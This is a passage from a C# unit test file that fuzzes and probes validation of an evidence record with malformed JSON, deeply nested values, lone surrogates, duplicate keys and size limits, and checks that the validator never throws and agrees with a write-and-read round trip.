        string? Value() => !Rarely(3) ? Pick("1", "null", "\"overlap\"", "true", "[1,2]", "{\"a\":1}", "\"é\\\"\"", "201", "{\"a\":[{\"b\":null}]}")
            : Pick<string?>(" 1", "{\"a\":1,\"a\":2}", "{\"a\":{\"b\":1,\"b\":1}}", "[{\"a\":1,\"a\":1}]", "{\"b\":1,\"a\":2}", "1.0", "1e2", "12345678901234567890123456789", "\"\uD800\"", "\"a\uDFFFb\"", "\"\\ud800\"", "", "nul", null, "\"\u00e9\"",
                Deep(27), Deep(28), Deep(29), Deep(30), Deep(31), Deep(32), Deep(33), Deep(40), Deep(29, false), Deep(30, false), Deep(31, false), Deep(200),
                "\"" + new string('x', 3998) + "\"", "\"" + new string('x', 5000) + "\"", "\"" + new string('x', 262142) + "\"", "\"" + new string('x', 262143) + "\"", "\"\\u0001\"", "\"\u0001\"", "[1,2", "1 2");
        AppCut? Cut() => !Rarely(6) ? null : Pick<AppCut?>(new AppCut(5000, digest), new AppCut(0, digest), new AppCut(-1, digest), new AppCut(5000, "sha256:x"), new AppCut(5000, null!), new AppCut(long.MaxValue, digest), new AppCut(3998, digest));

        var things = Rarely(200) ? Pick(2000, 2001, 2500) : random.Next(0, 5);
        var assertions = new List<AppAssertion>();
        for (var i = 0; i < things; i++)
        {
            var cut = things > 100 ? null : Cut();
            var actual = things > 100 ? "1" : cut != null && !Rarely(4) ? "\"" + new string('x', Pick(3998, 3990, 3989, 3999)) + "\"" : Value();
            assertions.Add(Rarely(60) && things < 100 ? null! : new AppAssertion(Name("step" + (Rarely() ? 0 : i))!, Name("id" + i)!, Rarely() ? Pick(0, -1, 1, int.MaxValue) : i + 1,
                Rarely() ? Pick<string>("passed", "", null!, "Held") : Pick(AssertionOutcome.Held, AssertionOutcome.Failed, AssertionOutcome.NotObserved),
                things > 100 || !Rarely(6) ? "1" : Value()!, actual!, Rarely(5), cut));
        }
        var kept = Rarely(200) ? Pick(2000, 2001) : random.Next(0, 3);
        var artifacts = Enumerable.Range(0, kept).Select(i => Rarely(60) && kept < 100 ? null! : new ArtifactRef(Id("artifact-" + (Rarely() ? 0 : i))!, Rarely() ? Pick<string>("sha256:x", "", null!, digest.ToUpperInvariant()) : digest)).ToList();
        var landing = random.Next(4) == 0;
        var e = new AppEvidence(Id("evidence-1")!, Id("run1")!, Id("t3")!, Id("a5")!, Id("invocation-1")!,
            Rarely() ? Pick<string>("because", "", null!) : landing ? CheckPurpose.Landing : CheckPurpose.Candidate,
            Rarely() ? Pick<string>("5e4d3c2b", "main", "", null!, commit.ToUpperInvariant()) : commit, Rarely() ? Pick<string>("x", null!) : commit, Rarely() ? Pick<string>("x", null!) : commit,
            landing ? (Rarely() ? Pick<string?>("main", null) : commit) : Rarely() ? commit : null, landing ? Id("landing-1") : Rarely() ? "landing-1" : null,
            Name("booking.overlap")!, Rarely() ? Pick(0, -1, int.MaxValue) : 1, Rarely() ? Pick<string>("booking", null!) : digest, Rarely() ? Pick<string>("x", null!) : digest,
            Name("booking-api-v1")!, Rarely() ? 0 : 1, Name("http")!, Rarely() ? 0 : 2,
            Rarely(40) ? null! : new AppObserved(Rarely() ? Pick<string?>("x", null) : digest, Rarely() ? Pick<string?>("x", null) : digest),
            Rarely(60) ? null! : assertions, Rarely() ? Pick<string>("fine", "", null!) : Pick(AppCompletion.All.ToArray()), Rarely() ? Pick<string>("fine", null!) : Pick(AppCleanup.All.ToArray()),
            Rarely(60) ? null! : artifacts,
            Pick(new DateTime(2030, 1, 15, 8, 0, 0, DateTimeKind.Utc), new DateTime(2030, 1, 15, 8, 0, 0, DateTimeKind.Unspecified), new DateTime(2030, 1, 15, 8, 0, 0, DateTimeKind.Local), DateTime.MinValue, DateTime.MaxValue, new DateTime(638000000000000001, DateTimeKind.Utc)));
        return random.Next(3) == 0 && mood > 1 ? e with { Says = [AppSays.Absent] } : Rarely(3) ? e with { Says = Pick<IReadOnlyList<string>>([AppSays.Absent], [AppSays.Absent], [], [null!], ["x"], [AppSays.Absent, AppSays.Absent], null!, ["\uD800"], ["absent", "x"]) } : e;
    }

    [Fact]
    public void Whether_evidence_is_whole_never_throws_and_is_exactly_whether_it_is_read_back()
    {
        var from = FactFixtures.Evidence();
        var random = new Random(20301);
        var (whole, not, thrown, disagree) = (0, 0, new List<string>(), new List<string>());
        for (var i = 0; i < 20000; i++)
        {
            var e = Generated(random, from);
            string? problem;
            try { problem = e.Problem; }
            catch (Exception ex) { if (thrown.Count < 5) thrown.Add($"#{i}: {ex.GetType().Name}"); continue; }
            var kept = Kept(e);
            if (problem == null != kept.Read) { if (disagree.Count < 8) disagree.Add($"#{i}: here {(problem == null ? "whole" : "not whole (" + problem + ")")}, and written and read: {(kept.Read ? "read" : kept.Why)}"); continue; }
            if (problem == null) { whole++; Assert.Equal(e.Fingerprint, kept.Fingerprint); } else { not++; Assert.DoesNotContain(problem, c => char.IsControl(c) || AppText.Unseen(c)); }
        }
        Assert.True(thrown.Count == 0, "Asking whether it is whole threw: " + string.Join("; ", thrown));
        Assert.True(disagree.Count == 0, string.Join("\n", disagree));
        // The generator makes enough of each for the answer to mean something.
        Assert.True(whole > 500 && not > 5000, $"{whole} whole, {not} not");
    }

    [Fact]
    public void What_the_reviews_probes_found_is_each_not_whole_and_nothing_throws()
    {
        var e = FactFixtures.Evidence();
        AppEvidence Seen(string actual) => e with { Assertions = [.. e.Assertions.Select(a => a.Id == "json.code" ? a with { Actual = actual } : a)] };
        var many = Enumerable.Range(0, 2001).Select(i => new AppAssertion("contained", "json.n" + i, 10 + i, AssertionOutcome.Held, "1", "1")).ToList();
        var kept = Enumerable.Range(0, 2001).Select(i => new ArtifactRef("artifact-n" + i, "sha256:" + new string('a', 64))).ToList();
        var probes = new (string What, AppEvidence Evidence, bool Whole)[]
        {
            ("a value 29 deep", Seen(Deep(29)), true),
            ("a value 30 deep", Seen(Deep(30)), false),
            ("a value 31 deep", Seen(Deep(31)), false),
            ("a value 32 deep", Seen(Deep(32)), false),
            ("an object 29 deep", Seen(Deep(29, false)), true),
            ("an object 30 deep", Seen(Deep(30, false)), false),
            ("a name twice in what was seen", Seen("{\"a\":1,\"a\":2}"), false),
            ("a name twice deeper in it", Seen("[{\"b\":{\"a\":1,\"a\":1}}]"), false),
            ("2000 things seen", e with { Assertions = [.. many.Take(2000)] }, true),
            ("2001 things seen", e with { Assertions = many }, false),
            ("2000 things kept beside it", e with { Artifacts = [.. kept.Take(2000)] }, true),
            ("2001 things kept beside it", e with { Artifacts = kept }, false),
            ("an id of white space outside ASCII", e with { EvidenceId = "\u00A0" }, false),
            ("a run of it", e with { RunId = "\u2003\u3000" }, false),
            ("an id with it inside", e with { EvidenceId = "a\u00A0b" }, true),
            ("half a pair in an id", e with { InvocationId = "\uD800" }, false),
            ("half a pair inside an id", e with { EvidenceId = "a\uDC00b" }, false),
            ("a whole pair in an id", e with { EvidenceId = "a\U0001F600b" }, true),
            ("what was seen in another spelling", Seen("1.0"), false),
            ("what was seen with its names in another order", Seen("{\"b\":1,\"a\":2}"), false),
            ("half a pair in what was seen", Seen("\"\uD800\""), false),
            ("half a pair in what a driver says", e with { Says = ["\uDC00"] }, false),
            ("a word that is null", e with { Says = [null!] }, false),
            ("no list of words", e with { Says = null! }, false),
            ("no list of things seen", e with { Assertions = null! }, false),
            ("a thing seen that is null", e with { Assertions = [null!] }, false),
            ("nothing observed", e with { Observed = null! }, false),
            ("no id", e with { EvidenceId = null! }, false),
            ("what was seen that is null", Seen(null!), false),
        };
        foreach (var (what, evidence, whole) in probes)
        {
            var problem = evidence.Problem;   // never throws
            Assert.True(problem == null == whole, $"{what}: {problem ?? "whole"}");
            Assert.True(Kept(evidence).Read == whole, $"{what}: written and read, {Kept(evidence).Why}");
        }
    }

    [Fact]
    public void How_much_evidence_holds_is_something_a_driver_can_ask_before_it_starts()
    {
        // And a file with half a pair in an id, however it is spelled there, is not read either.
        var half = FactFixtures.Text(FactFixtures.FailedEvidence).Replace("\"invocation-1\"", "\"invocation-\\ud800\"");
        Assert.Contains("\\ud800", half);
        Assert.Equal(FactProblem.Invalid, FactFixtures.RefusedFor(AppEvidence.Read(half)));

        Assert.Equal((2000, 2000, 29, 262144, 4 * 1024 * 1024), (AppEvidence.MaxAssertions, AppEvidence.MaxArtifacts, AppEvidence.MaxValueDepth, AppEvidence.MaxValue, AppEvidence.MaxFileBytes));
        Assert.Equal((FactObject.MaxItems, FactObject.MaxItems, FactObject.MaxBytes), (AppEvidence.MaxAssertions, AppEvidence.MaxArtifacts, AppEvidence.MaxFileBytes));
    }
}
